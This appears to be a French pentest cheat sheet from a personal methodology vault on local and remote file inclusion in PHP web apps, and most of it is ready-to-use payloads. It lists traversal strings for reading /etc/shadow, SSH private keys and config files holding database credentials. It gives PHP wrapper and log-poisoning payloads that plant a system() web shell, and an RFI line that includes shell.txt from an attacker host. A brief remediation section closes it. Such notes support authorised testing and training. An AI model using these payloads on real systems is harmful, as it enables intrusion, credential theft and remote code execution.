---
technique: "File Inclusion — LFI / RFI & Path Traversal"
os: Web
categorie: Inclusion de fichiers
tags: [web, lfi, rfi, path-traversal, rce]
---

> [[HOME]] · [[00-Methodologie-Web-Pentest]]

# File Inclusion — LFI / RFI

Principe : un paramètre contrôle **quel fichier le serveur inclut/affiche** (`?page=accueil`). Si c'est mal filtré, on lit des fichiers arbitraires (**LFI**), parfois on inclut un fichier distant (**RFI**), et souvent on remonte jusqu'à une **RCE**.

---

## 1. Path Traversal / LFI — détection
```
?page=/etc/passwd
?page=../../../../etc/passwd
?page=....//....//....//etc/passwd        (bypass filtre ../)
?page=../../../../etc/passwd%00            (null byte, vieux PHP)
?page=..%2f..%2f..%2fetc%2fpasswd          (URL-encodé)
```
Fichiers utiles (Linux) :
```
/etc/passwd   /etc/shadow   /etc/hosts
/var/www/html/config.php   /home/<user>/.ssh/id_rsa
/proc/self/environ   /var/log/apache2/access.log
```
Windows : `C:\Windows\System32\drivers\etc\hosts`, `C:\inetpub\...`, `C:\Windows\win.ini`

---

## 2. Wrappers PHP (lire le code source, exécuter)
```
# Lire le code source en base64 (contourne l'exécution PHP)
?page=php://filter/convert.base64-encode/resource=config.php
#   → décode le base64 → tu obtiens le code source (creds BDD souvent dedans)

# Exécution de code via data://
?page=data://text/plain,<?php system($_GET['c']); ?>&c=id

# input:// (POST body exécuté)
?page=php://input   + body: <?php system('id'); ?>
```

---

## 3. LFI → RCE : Log Poisoning
Si tu peux **lire un log** (access.log) via LFI, tu y injectes du PHP, puis tu l'inclus :
```bash
# 1. Injecter du PHP dans le log via le User-Agent
curl http://cible/ -A "<?php system(\$_GET['c']); ?>"
# 2. Inclure le log et exécuter
?page=/var/log/apache2/access.log&c=id
```
Autres sources empoisonnables : `/var/log/auth.log` (via un login SSH au nom `<?php...?>`), les mails, `/proc/self/environ`.

---

## 4. RFI (Remote File Inclusion)
Si `allow_url_include=On` (rare mais possible), on inclut un fichier **distant** :
```
?page=http://<MON_IP>/shell.txt
# shell.txt contient : <?php system($_GET['c']); ?>
```
Avec un serveur `python3 -m http.server` côté attaquant.

---

## Pièges
- Beaucoup de filtres cassent sur `....//` ou l'URL-encodage double (`%252e`).
- Le `%00` ne marche que sur du **vieux PHP (< 5.3.4)**.
- Pour `php://filter`, le résultat est en **base64** → pense à décoder.

## Remédiation
- Ne jamais inclure un fichier à partir d'une entrée utilisateur ; **whitelist** de pages.
- `allow_url_include=Off`, `allow_url_fopen=Off`, chroot/open_basedir.
